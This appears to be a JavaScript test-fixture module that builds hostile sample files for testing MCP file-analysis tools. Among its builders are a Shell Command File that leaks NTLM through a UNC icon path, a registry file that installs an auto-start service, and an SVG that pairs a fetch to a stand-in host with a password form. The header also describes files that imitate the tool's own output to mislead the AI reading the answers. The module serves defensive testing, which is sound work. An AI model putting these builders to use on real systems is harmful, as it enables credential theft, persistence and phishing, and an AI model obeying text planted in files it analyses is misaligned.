'use strict';
// ════════════════════════════════════════════════════════════════════════════
// mcp-hostile.js — files built to push the MCP tools' answers off their
// rules: text of the file where Loupe's words are, answers over their
// budget, rows that hide another, a first screen that says nothing was
// found. Each builder returns the bytes (a Buffer); none reads a file.
//
//   scf(sections)            a Shell Command File: [[name, [[key, value]]]]
//   manySections(n, len, w)  an SCF whose n section names are `len` long and
//                            start with `w`, after a section that leaks NTLM
//   jar(manifest, files)     a JAR: a MANIFEST.MF of [[key, value]] and
//                            [[name, text]] members
//   urls(n, host)            a text file of n distinct URLs
//   hiddenText(n)            n characters of text, most of them invisible
//                            (zero-width), which the answers show as
//                            ⟨U+XXXX⟩ (eight for one)
//   manyMembers(n, text, len)  a ZIP of n text members (stored): `text` and
//                            the member's number, or `text` repeated to
//                            `len` characters
//   reg(key)                 a .reg file that adds a service under `key`
//   svgScript(comment)       an SVG whose script holds `comment` and a fetch,
//                            beside a password form in a foreignObject
// ════════════════════════════════════════════════════════════════════════════

const ZD = require('./zip-damage.js');

function scf(sections) {
  return Buffer.from(sections.map(([name, kv]) => '[' + name + ']\r\n' + kv.map(([k, v]) => k + '=' + v + '\r\n').join('')).join(''));
}

function manySections(n, len, w) {
  const secs = [['Shell', [['Command', '2'], ['IconFile', '\\\\example.invalid\\s\\i.ico']]]];
  for (let i = 0; i < n; i++) {
    const name = (w + ' ' + String(i).padStart(4, '0') + ' ').padEnd(len, 'x');
    secs.push([name, [['K' + i, 'v' + i]]]);
  }
  return scf(secs);
}

function jar(manifest, files) {
  const mf = 'Manifest-Version: 1.0\r\n' + manifest.map(([k, v]) => k + ': ' + v + '\r\n').join('') + '\r\n';
  return ZD.zip([['META-INF/MANIFEST.MF', mf]].concat((files || []).map(([n, t]) => [n, t])));
}

function urls(n, host) {
  const out = [];
  for (let i = 0; i < n; i++) out.push('https://h' + String(i).padStart(4, '0') + '.' + (host || 'example.invalid') + '/p/' + i);
  return Buffer.from(out.join('\n') + '\n');
}

function hiddenText(n) {
  const run = 'ab\u200B\u200C\u200D\u2060\u200B\u200C\u200D\n';
  return Buffer.from(run.repeat(Math.ceil(n / run.length)).slice(0, n));
}

function manyMembers(n, text, len) {
  const files = [];
  for (let i = 0; i < n; i++) {
    const t = len ? (text || 'a').repeat(Math.ceil(len / (text || 'a').length)).slice(0, len) : (text || 'member ') + i + '\n';
    files.push(['m' + String(i).padStart(5, '0') + '.txt', t, { store: true }]);
  }
  return ZD.zip(files);
}

function reg(key) {
  return Buffer.from('Windows Registry Editor Version 5.00\r\n\r\n[' + key + ']\r\n"ImagePath"="C:\\\\Users\\\\Public\\\\u.exe"\r\n"Start"=dword:00000002\r\n');
}

function svgScript(comment) {
  return Buffer.from('<svg xmlns="http://www.w3.org/2000/svg" width="10" height="10">\n'
    + '<script><![CDATA[/* ' + comment + ' */ fetch("https://example.invalid/x")]]></script>\n'
    + '<foreignObject width="10" height="10"><div xmlns="http://www.w3.org/1999/xhtml"><form action="https://example.invalid/p">'
    + '<input type="password" name="p"/></form></div></foreignObject>\n</svg>\n');
}

module.exports = { svgScript, scf, manySections, jar, urls, hiddenText, manyMembers, reg };
